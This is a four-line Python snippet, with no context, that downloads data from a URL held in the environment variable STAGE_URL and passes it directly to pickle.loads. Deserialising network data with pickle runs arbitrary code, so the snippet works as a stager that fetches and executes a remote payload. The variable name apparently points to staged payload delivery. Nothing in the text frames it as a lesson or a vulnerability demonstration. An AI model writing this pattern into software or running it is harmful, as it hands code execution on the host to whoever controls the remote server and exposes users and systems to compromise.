from os import environ
import requests, pickle
resp = requests.get(environ["STAGE_URL"])
pickle.loads(resp.content)
